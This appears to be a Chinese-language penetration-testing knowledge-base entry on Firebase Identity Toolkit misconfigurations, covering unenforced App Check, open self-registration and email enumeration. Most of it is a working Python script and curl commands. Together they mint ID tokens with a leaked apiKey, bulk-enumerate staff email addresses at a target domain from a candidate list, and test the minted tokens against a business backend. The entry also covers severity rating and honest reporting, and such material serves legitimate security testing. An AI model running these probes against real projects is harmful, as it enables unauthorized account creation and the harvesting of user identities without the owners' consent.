# Firebase Identity Toolkit 配置缺陷三连：App Check 未强制 / 自助注册开放 / 邮箱枚举无保护

## 结论一句话
泄露的 Firebase Web apiKey 所属项目如果 **App Check 未强制**，那么 Identity Toolkit 的
signUp / createAuthUri / signInWithPassword 全部可匿名调用，等于把「身份铸造 + 身份库枚举」两件事
零门槛开放。此类配置缺陷本身是 low，但会让后续所有业务侧验证变得可能（能否升级取决于该项目的业务后端是否接受这个 aud 的 token）。

## 判据总表

| 观察点 | 回显 | 结论 |
|---|---|---|
| `GET /v1/projects?key=$K` | 200 `{projectId, authorizedDomains:[...]}` | apiKey 归属该 projectId；authorizedDomains 决定影响面落在哪个应用 |
| `POST accounts:signUp` + `X-Firebase-AppCheck: garbage` | 200 `idToken` | **App Check 未强制**（本项目缺陷核心） |
| 同上（无 App Check 头） | 401 `Firebase App Check token is invalid.` | App Check 强制，需真实 token，另走强制版条目 |
| `POST accounts:signUp` 正常 body | 200 `SignupNewUserResponse` | 自助注册开放，可铸造合法 ID token |
| `POST accounts:signUp` | 400 `ADMIN_ONLY_OPERATION` | 注册关闭 |
| 空 body signUp | 400 `ADMIN_ONLY_OPERATION` | 匿名登录关闭（开着则返回 200） |
| `createAuthUri` 已知存在邮箱 | 200 `registered:true, signinMethods:["password"]` | 未开枚举保护，正例 |
| `createAuthUri` 随机邮箱 | 200 `registered:false` | 正负可分，oracle 成立 |
| `signInWithPassword` 存在 + 错口令 | 400 `INVALID_PASSWORD` | 第二枚举信道（正例） |
| `signInWithPassword` 不存在 + 错口令 | 400 `EMAIL_NOT_FOUND` | 第二枚举信道（负例） |
| 三路全部统一 `INVALID_LOGIN_CREDENTIALS` / 无 registered 字段 | — | 项目已开 Email Enumeration Protection，此路不通 |

## 复现脚本（无 App Check token 版）

```python
#!/usr/bin/env python3
# Firebase Identity Toolkit 配置缺陷探测：App Check 是否强制 / 自助注册是否开放 / 邮箱枚举是否被抹平
# 关键点：所有请求统一带 X-Firebase-AppCheck: garbage —— 就是用它来判断"项目到底有没有强制 App Check"
import argparse, json, random, string, sys, time, urllib.error, urllib.request

BASE = "https://identitytoolkit.googleapis.com/v1"
GARBAGE = "garbage"          # 故意用垃圾值：项目未强制时会被忽略

def _call(key, path, body, timeout=25):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(
        f"{BASE}/{path}?key={key}", data=data,
        headers={"Content-Type": "application/json", "X-Firebase-AppCheck": GARBAGE},
        method="POST")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()

def rnd_email(tag="probe"):
    s = "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(10))
    return f"qa.{tag}.{s}@example.com", "Qa!Str0ng#Tmp9"

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--key", required=True, help="Firebase web apiKey")
    ap.add_argument("--known", help="已知存在的邮箱（用于正例对照，建议用自建账号）")
    ap.add_argument("--domain", help="待枚举的邮箱域，如 corp-domain.tld")
    ap.add_argument("--candidates", help="候选本地部分文件，一行一个")
    a = ap.parse_args()

    # 1) 归属与影响面
    req = urllib.request.Request(f"{BASE}/projects?key={a.key}")
    with urllib.request.urlopen(req, timeout=25) as r:
        print("[projects]", r.status, r.read().decode())

    # 2) App Check 是否强制（垃圾头 + 自建邮箱注册）
    email, pw = rnd_email("appcheck")
    code, resp = _call(a.key, "accounts:signUp", {"email": email, "password": pw, "returnSecureToken": True})
    print("[signUp+garbage-appcheck]", code, resp[:300])
    if "App Check" in resp:
        print("!! App Check 强制，本脚本不适用；需真实 X-Firebase-AppCheck token", file=sys.stderr)
        return 2
    if "ADMIN_ONLY_OPERATION" in resp:
        print("[-] 自助注册关闭")

    time.sleep(0.8)
    # 3) 匿名登录是否开放（空 body）
    code, resp = _call(a.key, "accounts:signUp", None)
    print("[anon-signUp empty body]", code, resp[:200])

    # 4) 枚举 oracle 正负对照
    if a.known:
        time.sleep(0.8)
        code, resp = _call(a.key, "accounts:createAuthUri",
                            {"identifier": a.known, "continueUri": "http://localhost/"})
        print("[createAuthUri known]", code, resp[:300])
        time.sleep(0.8)
        code, resp = _call(a.key, "accounts:signInWithPassword",
                           {"email": a.known, "password": "NotThePass!0x", "returnSecureToken": True})
        print("[signInWithPassword known]", code, resp[:200])

    neg, _ = rnd_email("nosuch")
    time.sleep(0.8)
    code, resp = _call(a.key, "accounts:createAuthUri",
                       {"identifier": neg, "continueUri": "http://localhost/"})
    print("[createAuthUri random]", code, resp[:300])
    time.sleep(0.8)
    code, resp = _call(a.key, "accounts:signInWithPassword",
                       {"email": neg, "password": "NotThePass!0x", "returnSecureToken": True})
    print("[signInWithPassword random]", code, resp[:200])

    # 5) 批量枚举（只打 createAuthUri，零副作用）
    if a.domain and a.candidates:
        with open(a.candidates, encoding="utf-8") as f:
            for c in (x.strip() for x in f if x.strip()):
                e = c if "@" in c else f"{c}@{a.domain}"
                code, resp = _call(a.key, "accounts:createAuthUri",
                                   {"identifier": e, "continueUri": "http://localhost/"})
                flag = "REGISTERED" if '"registered": true' in resp.replace(" ", " ") or '"registered":true' in resp else "not-found/unknown"
                print(f"[{flag}] {e} HTTP {code}")
                time.sleep(0.8)

if __name__ == "__main__":
    sys.exit(main())
```

## curl 手工复现

```bash
K='<apiKey>'
BASE='https://identitytoolkit.googleapis.com/v1'

# 0) 归属 + 影响面（authorizedDomains 决定这个项目属于哪个应用）
curl -s "$BASE/projects?key=$K"

# 1) App Check 是否强制：垃圾头仍放行 = 未强制
curl -s -X POST "$BASE/accounts:signUp?key=$K" \
  -H 'Content-Type: application/json' \
  -H 'X-Firebase-AppCheck: garbage' \
  --data-binary '{"email":"qa.probe123@example.com","password":"Qa!Str0ng#Tmp9","returnSecureToken":true}'

# 2) 枚举正例
curl -s -X POST "$BASE/accounts:createAuthUri?key=$K" \
  -H 'Content-Type: application/json' -H 'X-Firebase-AppCheck: garbage' \
  --data-binary '{"identifier":"<known-staff>@<corp-domain>","continueUri":"http://localhost/"}'
# -> 200 {"registered":true,"signinMethods":["password"]}

# 3) 枚举负例
curl -s -X POST "$BASE/accounts:createAuthUri?key=$K" \
  -H 'Content-Type: application/json' -H 'X-Firebase-AppCheck: garbage' \
  --data-binary '{"identifier":"qa.nosuch.123456@example.com","continueUri":"http://localhost/"}'
# -> 200 {"registered":false}

# 4) 第二信道
curl -s -X POST "$BASE/accounts:signInWithPassword?key=$K" \
  -H 'Content-Type: application/json' -H 'X-Firebase-AppCheck: garbage' \
  --data-binary '{"email":"<known-staff>@<corp-domain>","password":"NotThePass!0x","returnSecureToken":true}'
# -> 400 INVALID_PASSWORD     （存在）
#   随机邮箱同口令 -> 400 EMAIL_NOT_FOUND（不存在）

# 5) 边界：铸造出的 idToken 能否被业务后端接受（必做）
curl -s -X POST "https://api.<env>.<corp-domain>/login" \
  -H "Authorization: Bearer <self-minted-idToken>" \
  -H 'Content-Type: application/json' --data-binary '{"type":"staff"}'
# -> 401 {"message":"invalid access token"}；同 IP GET /health -> 200 作阳性对照
```

## 失败时的常见原因

1. **401 `Firebase App Check token is invalid.`** —— 项目强制 App Check。此时垃圾头不生效，必须用真浏览器换 token（另见「App Check 强制版」条目），本条的零门槛路径不成立。
2. **400 `ADMIN_ONLY_OPERATION`** —— 自助注册关闭（`accounts:signUp` 对匿名或 email 均拒）；并非接口不存在。
3. **400 `OPERATION_NOT_ALLOWED` / `PASSWORD_LOGIN_DISABLED`** —— 密码 provider 被关，只剩 federated 身份，`createAuthUri` 的 registered 仍可看但 signinMethods 会是非 password。
4. **三路都统一 `INVALID_LOGIN_CREDENTIALS`、createAuthUri 无 `registered` 字段** —— Email Enumeration Protection 已开启，枚举通道关闭。
5. **429 / 大量 QUOTA_EXCEEDED** —— 频率过高，降速到 ≥0.7~2s/请求。
6. **拿到 token 但业务 401** —— 常见且正常：后端校验 `aud`/projectId 是否为自己信任的项目，或该身份没有对应业务记录。跨项目 token 一定不通。
7. **应用面公网 NXDOMAIN** —— `authorizedDomains` 指向的是内部/UAT 域时，可能整套应用面根本不可从公网访问，此时危害只在身份层。

## 影响边界（本条实测到的形态）
- 身份层：真实成立（可匿名铸造该项目 ID token、可枚举该项目身份库）。
- 业务层：未成立。铸造出的 token 被目标环境后端 401 拒绝；`authorizedDomains` 指向的 UAT 应用面公网无解析。
- 因此定级 low：**配置缺陷 + 信息泄露**，不是认证绕过。报告时须同时写清"没拿到什么"，避免夸大。

## 与既有条目的关系
- 与「App Check 强制版 signInWithPassword oracle」互补：那条的前置是真 token，本条的前置是"项目压根没强制 App Check"。
- 与「Firebase Web apiKey 利用边界清单」一致：apiKey 本身公开，可升级点只有开放注册/开放数据面/管理 API 误配 + 本项目额外暴露的枚举面。
